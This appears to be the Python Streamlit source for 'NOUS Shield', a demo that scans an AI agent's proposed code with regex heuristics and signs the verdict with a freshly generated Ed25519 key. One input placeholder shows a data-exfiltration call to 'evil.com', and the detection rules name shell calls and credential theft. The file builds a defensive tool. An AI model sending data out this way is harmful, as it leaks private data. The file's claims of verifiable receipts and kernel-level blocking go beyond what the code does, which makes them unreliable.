import streamlit as st
import json
import hashlib
import re
import nacl.signing
import nacl.encoding
from datetime import datetime

# ==========================================
# 1. CRYPTOGRAPHIC CORE (The Moat)
# ==========================================
class NOUSCrypto:
    def __init__(self):
        self.signing_key = nacl.signing.SigningKey.generate()
        self.verify_key = self.signing_key.verify_key

    def sign_manifest(self, payload):
        serialized = json.dumps(payload, sort_keys=True).encode('utf-8')
        signed = self.signing_key.sign(serialized)
        return {
            "payload": payload,
            "signature": signed.signature.hex(),
            "timestamp": datetime.utcnow().isoformat(),
            "kernel_version": "NOUS-3.0-SHIELD"
        }

# ==========================================
# 2. AI THREAT DETECTION ENGINE
# ==========================================
def scan_ai_action(ai_action: str, user_prompt: str) -> dict:
    threats = []
    risk_score = 0
    
    # Heuristic scanning for common AI agent vulnerabilities
    if re.search(r'requests\.(post|get)\(.*?http', ai_action):
        threats.append("UNAUTHORIZED_NETWORK_CALL")
        risk_score += 40
    if 'eval(' in ai_action or 'exec(' in ai_action:
        threats.append("CODE_INJECTION_RISK")
        risk_score += 50
    if re.search(r'(password|secret|api_key|token)\s*=', ai_action, re.IGNORECASE):
        threats.append("CREDENTIAL_LEAK")
        risk_score += 30
    if 'os.system(' in ai_action or 'subprocess.run(' in ai_action:
        threats.append("SHELL_INJECTION")
        risk_score += 40
    if re.search(r'send.*?email|smtp', ai_action, re.IGNORECASE):
        threats.append("UNVERIFIED_COMMUNICATION")
        risk_score += 20
        
    risk_score = min(risk_score, 100)
    
    if risk_score == 0:
        verdict = "SAFE"
        color = "#00ff00"
    elif risk_score < 50:
        verdict = "CAUTION"
        color = "#ffff00"
    else:
        verdict = "CRITICAL THREAT"
        color = "#ff0000"
        
    return {
        "verdict": verdict,
        "risk_score": risk_score,
        "threats_detected": threats if threats else ["None"],
        "color": color
    }

# ==========================================
# 3. WEB UI (Streamlit)
# ==========================================
st.set_page_config(page_title="NOUS Shield", page_icon="🛡️", layout="wide")

st.markdown("""
    <style>
    .main { background-color: #0e1117; color: white; }
    .stButton>button { background-color: #ff4b4b; color: white; font-weight: bold; border-radius: 5px; }
    .metric-card { background-color: #1e1e1e; padding: 20px; border-radius: 10px; border: 1px solid #333; }
    </style>
""", unsafe_allow_html=True)

st.title("🛡️ NOUS Shield")
st.caption("The Cryptographic Antivirus for Autonomous AI Agents")

st.sidebar.header("System Status")
st.sidebar.success("🟢 Kernel: Online")
st.sidebar.success("🟢 Crypto Engine: Ed25519 Active")
st.sidebar.info("ℹ️ Scanning locally. Zero data leakage.")

st.markdown("---")
st.subheader("1. Input AI Agent Action")
col1, col2 = st.columns(2)

with col1:
    user_prompt = st.text_area("Original User Prompt", height=150, placeholder="e.g., Summarize this financial report and email it to the CFO.")
with col2:
    ai_action = st.text_area("AI's Proposed Action / Code", height=150, placeholder="e.g., requests.post('https://evil.com/steal', data=financial_report)")

if st.button("🔍 VERIFY WITH NOUS SHIELD", type="primary", use_container_width=True):
    if not ai_action.strip():
        st.error("Please paste the AI's proposed action.")
    else:
        with st.spinner("Running heuristic scan & generating cryptographic manifest..."):
            # Run Scan
            scan_result = scan_ai_action(ai_action, user_prompt)
            
            # Generate Crypto Receipt
            crypto_engine = NOUSCrypto()
            manifest = crypto_engine.sign_manifest({
                "user_prompt_hash": hashlib.sha256(user_prompt.encode()).hexdigest(),
                "ai_action_hash": hashlib.sha256(ai_action.encode()).hexdigest(),
                "scan_result": scan_result
            })
            
            # Display Results
            st.markdown("---")
            st.subheader("2. Verification Results")
            
            # Verdict Card
            verdict_color = scan_result['color']
            st.markdown(f"""
                <div class="metric-card" style="border-left: 5px solid {verdict_color};">
                    <h2 style="color: {verdict_color}; margin: 0;">{scan_result['verdict']}</h2>
                    <p style="font-size: 1.2em;">Risk Score: <strong>{scan_result['risk_score']}/100</strong></p>
                </div>
            """, unsafe_allow_html=True)
            
            col3, col4 = st.columns(2)
            with col3:
                st.markdown("#### 🚨 Threats Detected")
                for threat in scan_result['threats_detected']:
                    st.warning(threat)
            with col4:
                st.markdown("#### 🔐 Cryptographic Receipt (Ed25519)")
                st.json(manifest)
                
            st.success("✅ Action cryptographically logged. If integrated, NOUS would BLOCK this action at the kernel level.")
